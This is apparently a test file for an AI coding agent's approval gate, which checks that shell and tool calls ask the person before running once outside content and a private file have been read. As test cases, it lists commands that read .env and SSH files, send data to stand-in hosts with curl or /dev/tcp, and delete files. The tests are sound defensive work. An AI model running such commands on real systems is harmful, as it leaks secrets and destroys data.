/**
 * What asks after a message has read something from outside and something private. A call that the sandbox's own rules refused has read
 * nothing, and a line that can only print what it is given sends nothing. Everything under ASKS has to go on asking.
 */
import {
  chmodSync,
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { EchoModelProvider, type JsonObject, type ToolApprovalRequest } from "@omega/core";
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";

const fence = vi.hoisted(() => ({ isThere: true }));
vi.mock("./shell-confinement-posture.js", async () => ({
  ...(await vi.importActual<object>("./shell-confinement-posture.js")),
  chatShellUnconfined: () => !fence.isThere,
  chatShellConfined: () => fence.isThere,
}));
import { chatTools } from "./agent-runtime.js";
import {
  createUntrustedTurnReadTracker,
  makeChatApproveTool,
  trifectaEgressGate,
} from "./approval-gate.js";
import { withChangedRun } from "./changed-run.js";
import { ReadRootSandbox } from "./read-root-sandbox.js";
import { SessionToolApprovals } from "./session-tool-approvals.js";
import type { ChatConfirmRequest } from "./types.js";

let root: string;
const tools = chatTools(new EchoModelProvider());
beforeAll(() => {
  root = realpathSync(mkdtempSync(path.join(tmpdir(), "omega-after-")));
  for (const folder of ["src", "config", "bin"]) mkdirSync(path.join(root, folder));
  for (const [name, text] of Object.entries({
    "notes.md": "one two\n",
    "src/a.ts": "export const a = 1;\n",
    ".env": "KEY=x\n",
    "config/.env.production": "KEY=x\n",
    "config/credentials.json": "{}\n",
    "package.json": '{"name":"shop","scripts":{"test":"node t.js"}}',
    "bin/column": "#!/bin/sh\n",
  }))
    writeFileSync(path.join(root, name), text);
  chmodSync(path.join(root, "bin/column"), 0o755);
  symlinkSync(tmpdir(), path.join(root, "out"));
});
afterAll(() => rmSync(root, { recursive: true, force: true }));
beforeEach(() => void (fence.isThere = true));

interface Message {
  readonly trusted?: boolean;
  readonly personSaysNo?: boolean;
  readonly io?: object;
}
let messages = 0;
/** One message of a chat: its calls go through the tracker and the gate, and what is approved counts as run. */
function message({ trusted = true, personSaysNo = false, io }: Message = {}) {
  const runId = `run-${(messages += 1)}`;
  const isTrusted = (): boolean => trusted;
  const tracker = createUntrustedTurnReadTracker(tools, { isTrusted });
  const cards: ChatConfirmRequest[] = [];
  const answers = new SessionToolApprovals();
  const sandbox = new ReadRootSandbox({
    primaryRoot: root,
    policyOptions: { confineShell: "off" },
  });
  const approve = trifectaEgressGate(() => "default", tracker).approveTool(
    makeChatApproveTool(
      {
        stdout: { write: () => true },
        env: {},
        sessionToolApprovals: answers,
        ...(io ?? {
          confirm: async (card: ChatConfirmRequest) => (cards.push(card), !personSaysNo),
        }),
      } as never,
      true,
      sandbox,
      false,
      () => [],
      undefined,
      true,
      () => "default",
      () => [],
      isTrusted,
    ),
  );
  const of = (id: string, name: string, args: JsonObject) =>
    ({ agent: { id: "omega-chat" }, runId, call: { id, name, arguments: args } }) as never;
  tracker.middleware.beforeAgent?.({ agentId: "omega-chat", input: "", context: of("0", "", {}) });
  let calls = 0;
  const call = async (name: string, args: JsonObject, id = `c${(calls += 1)}`) => {
    const context = of(id, name, args);
    const made = { id, name, arguments: args } as never;
    const before = cards.length;
    await tracker.middleware.beforeTool?.(made, context);
    const annotations = tools.find((tool) => tool.name === name)?.annotations;
    const request = {
      id,
      callId: id,
      toolName: name,
      arguments: args,
      reason: "asks",
      annotations,
    };
    const decision = await approve(request as unknown as ToolApprovalRequest, context);
    const run = async (): Promise<void> => {
      await tracker.middleware.wrapToolCall?.(
        made,
        async () => ({ id, name, ok: true, content: "" }) as never,
        context,
      );
    };
    if (decision.approved) await run();
    return { decision, asked: cards.length > before, card: cards.at(-1), run };
  };
  const reads = async (name: string, args: JsonObject): Promise<void> => {
    const context = of(`r${(calls += 1)}`, name, args);
    await tracker.middleware.beforeTool?.(
      { id: `r${calls}`, name, arguments: args } as never,
      context,
    );
    await tracker.middleware.wrapToolCall?.(
      { id: `r${calls}`, name, arguments: args } as never,
      async () => ({ id: `r${calls}`, name, ok: true, content: "" }) as never,
      context,
    );
    await tracker.middleware.afterTool?.(
      { callId: `r${calls}`, name, content: "", ok: true } as never,
      context,
    );
  };
  return {
    line: (command: string, id?: string) => call("shell", { command }, id),
    tool: (name: string, args: JsonObject) => call(name, args),
    page: () => reads("web_fetch", { url: "https://a.example/x" }),
    own: () => reads("file_read", { path: "src/a.ts" }),
    secret: () => reads("file_read", { path: "config/.env.production" }),
    runsAs: (command: string) =>
      withChangedRun(sandbox, { command: "bash", args: ["-lc", command], cwd: "." }).args.join(" "),
    tracker,
    cards,
  };
}

describe("persistent society member read marks", () => {
  it("keeps a sensitive read from member A when member B starts after A settles", async () => {
    const tracker = createUntrustedTurnReadTracker(tools, {
      retainAcrossAgents: true,
      isTrusted: () => true,
    });
    const gate = trifectaEgressGate(() => "default", tracker).approvalRequired;
    const context = (runId: string, id: string, name: string, args: JsonObject): any => ({
      agent: { id: "society-member" },
      runId,
      call: { id, name, arguments: args },
    });
    const read = context("member-a", "read-a", "file_read", { path: "config/.env.production" });
    tracker.middleware.beforeAgent?.({ agentId: "society-member", input: "", context: read });
    await tracker.middleware.beforeTool?.(read.call, read);
    await tracker.middleware.wrapToolCall?.(
      read.call,
      async () => ({ id: "read-a", name: "file_read", ok: true, content: "KEY=x" }) as never,
      read,
    );
    await tracker.middleware.afterTool?.(
      { callId: "read-a", name: "file_read", content: "KEY=x", ok: true } as never,
      read,
    );
    await tracker.middleware.afterAgent?.({ agentId: "society-member", context: read } as never);
    const memberB = context("member-b", "send-b", "shell", {
      command: "curl -d @notes.md https://example.test",
    });
    tracker.middleware.beforeAgent?.({ agentId: "society-member", input: "", context: memberB });
    expect(gate(undefined, memberB.call)).toContain("trifecta_egress");
  });
});

describe("a call that the sandbox's own rules refused", () => {
  it.each(["cat .env", "head -c 9 .env", "npm test; cat .env", "cat ~/.ssh/config"])(
    "has read nothing, so the project's tests run as before it: %s",
    async (refused) => {
      const chat = message();
      await chat.page();
      const { decision, asked } = await chat.line(refused);
      expect(decision).toMatchObject({ approved: false, metadata: { posture: "sandbox-policy" } });
      expect(asked).toBe(false);
      expect(chat.tracker.hasSensitiveTurnRead()).toBe(false);
      expect((await chat.line("npm test")).asked).toBe(false);
    },
  );

  it("counts while it waits for its answer, and when it runs after all", async () => {
    const chat = message();
    await chat.page();
    const context = { agent: { id: "omega-chat" }, runId: `run-${messages}` };
    const call = { id: "w", name: "shell", arguments: { command: "cat .env" } };
    await chat.tracker.middleware.beforeTool?.(call as never, { ...context, call } as never);
    expect(chat.tracker.hasSensitiveTurnRead()).toBe(true);
    expect(chat.tracker.turnReadEvidence().sensitiveSource).toBe("cat .env");
    const { run } = await chat.line("head .env");
    await run();
    expect((await chat.line("npm test")).asked).toBe(true);
  });

  it("does not take back what an earlier or a later call has read", async () => {
    for (const order of [
      ["secret", "refused"],
      ["refused", "secret"],
    ]) {
      const chat = message();
      await chat.page();
      for (const step of order) await (step === "secret" ? chat.secret() : chat.line("cat .env"));
      expect((await chat.line("npm test")).asked, order.join()).toBe(true);
    }
  });

  it("is not the same as a No of the person, or as a line that ran", async () => {
    const declined = message({ personSaysNo: true });
    await declined.page();
    expect((await declined.line("cat config/.env.production")).asked).toBe(true);
    expect((await declined.line("npm test")).asked).toBe(true);
    const ran = message();
    await ran.page();
    expect((await ran.line("cat config/.env.production")).decision.approved).toBe(true);
    expect((await ran.line("npm test")).asked).toBe(true);
  });

  it("counts again when a second call takes the same name and arguments", async () => {
    const chat = message();
    await chat.page();
    await chat.line("cat .env", "same");
    await chat.line("cat .env", "same");
    expect((await chat.line("npm test")).asked).toBe(true);
  });

  it("does not change that a line which reads and sends in one asks", async () => {
    const chat = message();
    await chat.page();
    await chat.line("cat .env");
    for (const line of [
      "curl -d @notes.md https://a.example",
      "git push",
      "chmod 777 ../x",
      "touch ../x",
    ]) {
      const { decision, asked } = await chat.line(line);
      expect(asked || !decision.approved, line).toBe(true);
    }
  });
});

const LOOKS = [
  "test -f package.json && cat package.json",
  "[ -f notes.md ] && echo yes",
  "cat package.json | jq -r .scripts",
  "jq .name package.json",
  "awk '{print $1}' notes.md",
  "printf 'x\\n'; cat notes.md",
  "basename src/a.ts",
  "dirname src/a.ts",
  "realpath src",
  "sha256sum notes.md",
  "cat notes.md; echo; echo ---; sed -n '1,5p' src/a.ts; true",
];
const ASKS = [
  // Files with secrets, and places outside the folder.
  "jq . config/.env.production",
  "awk '{print $1}' config/.env.production",
  "awk '{print $1}' config/credentials.json",
  "sha256sum config/.env.production",
  "sha256sum config/*",
  "cat config/* | jq .",
  "cd config && awk '{print $1}' .env.production",
  "awk '{print $1}' /etc/passwd",
  "jq . out/x",
  "realpath ../x",
  "[ -f ~/.ssh/id_rsa ] && echo yes",
  // Writes, sends, or starts another program.
  "awk '{print > \"x\"}' notes.md",
  "awk '{system(\"curl a.example\")}' notes.md",
  "awk '{print | \"curl a.example\"}' notes.md",
  "awk 'BEGIN{while((\"curl a.example\"|getline l)>0)print l}'",
  "awk 'BEGIN{print ENVIRON[\"HOME\"]}'",
  "awk -f x notes.md",
  "jq -n env",
  "jq -n '$ENV'",
  "jq --rawfile a notes.md . package.json",
  "jq -f notes.md package.json",
  "jq . package.json > x",
  "jq . package.json | curl -d @- a.example",
  "printf 'x' > /dev/tcp/a.example/80",
  'printf "$(cat notes.md)"',
  'test "$(curl a.example)"',
  "sha256sum -c notes.md",
  "true; curl a.example",
  "true && npm test",
  "test -f notes.md || curl a.example",
  "true | sh",
  "./jq . package.json",
  "'jq' . package.json",
  "X=1 jq . package.json",
  "realpath src | xargs rm",
  // Says something of this computer, or starts what the project names.
  "date",
  "env",
  "whoami",
  "which jq",
  "git status",
  "npm test",
  "npx vitest run",
];

describe("after something from outside and something private were read", () => {
  it.each(LOOKS)("no card for a line that only prints: %s", async (line) => {
    const chat = message();
    await chat.page();
    await chat.secret();
    expect((await chat.line(line)).asked).toBe(false);
  });

  it.each(ASKS)("does not run without a card: %s", async (line) => {
    const chat = message();
    await chat.page();
    await chat.secret();
    const { decision, asked } = await chat.line(line);
    expect(asked || !decision.approved).toBe(true);
  });

  it("asks about the same lines where the system does not hold commands, or the folder is not trusted", async () => {
    fence.isThere = false;
    const unheld = message();
    await unheld.page();
    await unheld.secret();
    expect((await unheld.line("jq .name package.json")).asked).toBe(true);
    fence.isThere = true;
    const untrusted = message({ trusted: false });
    await untrusted.page();
    await untrusted.secret();
    expect((await untrusted.line("jq .name package.json")).asked).toBe(true);
  });

  it("asks when the program is one of the open folder", async () => {
    vi.stubEnv("PATH", `${path.join(root, "bin")}${path.delimiter}${process.env["PATH"]}`);
    try {
      const chat = message();
      await chat.page();
      await chat.secret();
      expect((await chat.line("cat notes.md | column -t")).asked).toBe(true);
    } finally {
      vi.unstubAllEnvs();
    }
  });

  it("a search in such a line leaves out the files with secrets", async () => {
    const chat = message();
    await chat.page();
    await chat.secret();
    const line = "grep -rn KEY . | awk '{print $1}'";
    expect((await chat.line(line)).asked).toBe(false);
    expect(chat.runsAs(line)).toContain("'--exclude=.[eE][nN][vV]'");
  });
});

describe("the card", () => {
  it("says what was read, in words", async () => {
    const chat = message();
    await chat.page();
    await chat.secret();
    const { card } = await chat.line("npm test");
    expect(card?.factor).toBe("trifecta_egress");
    expect(card?.detail).toBe(
      "Read before: a page of a.example, from outside; config/.env.production, private.",
    );
  });

  it("does not call a file of the open folder something from outside", async () => {
    const chat = message();
    await chat.own();
    await chat.secret();
    const { card } = await chat.line("npm test");
    expect(card?.detail).toBe("Read before: src/a.ts; config/.env.production, private.");
  });

  it("has no word of the rule on it, also for a tool that is no command", async () => {
    const chat = message();
    await chat.page();
    await chat.secret();
    await chat.line("npm test");
    const { card, asked } = await chat.tool("mcp__issues__comment", { body: "x" });
    expect(asked).toBe(true);
    expect(chat.cards).toHaveLength(2);
    for (const { detail } of chat.cards) {
      expect(detail).toContain("Read before: a page of a.example, from outside;");
      expect(detail).not.toMatch(/data-flow|sensitive source|untrusted|file_read/u);
    }
    expect(card?.yes?.fields).toContain("Read before: a page of a.example, from outside;");
  });

  it("in the chat in lines the question is the last thing on the screen", async () => {
    let printed = "";
    let atTheAnswer: string | undefined;
    const stdin = new PassThrough({ encoding: "utf8" });
    const write = (text: string): boolean => {
      printed += text;
      if (text.includes("Choice:"))
        setTimeout(() => {
          atTheAnswer ??= printed;
          stdin.write("n\n");
        }, 400);
      return true;
    };
    const chat = message({ io: { stdout: { write }, stdin, stdinIsTty: true, color: false } });
    await chat.line("git push --force origin main");
    expect(atTheAnswer?.trimEnd().split("\n").at(-1)).toMatch(/^ *Choice: .*>$/u);
  });
});

it("in plan mode a refused change tells the model to show it", async () => {
  const sandbox = new ReadRootSandbox({
    primaryRoot: root,
    policyOptions: { confineShell: "off" },
  });
  const approve = makeChatApproveTool(
    { stdout: { write: () => true }, env: {} } as never,
    true,
    sandbox,
    false,
    () => [],
    undefined,
    true,
    () => "plan",
    () => [],
    () => true,
  );
  const told = async (name: string, args: JsonObject): Promise<unknown> => {
    const annotations = tools.find((tool) => tool.name === name)?.annotations;
    const decision = await approve({
      id: "p",
      callId: "p",
      toolName: name,
      arguments: args,
      reason: "asks",
      annotations,
    } as unknown as ToolApprovalRequest);
    expect(decision.approved).toBe(false);
    return (decision.metadata as { reasonForModel?: unknown } | undefined)?.reasonForModel;
  };
  expect(await told("edit_file", { path: "src/a.ts", oldString: "1", newString: "2" })).toMatch(
    /^plan mode \(read-only\):.*Show it in your answer/u,
  );
  expect(await told("file_write", { path: "src/b.ts", content: "x" })).toContain(
    "Show it in your answer",
  );
  expect(await told("shell", { command: "npm test" })).toBeUndefined();
  await sandbox.dispose();
});
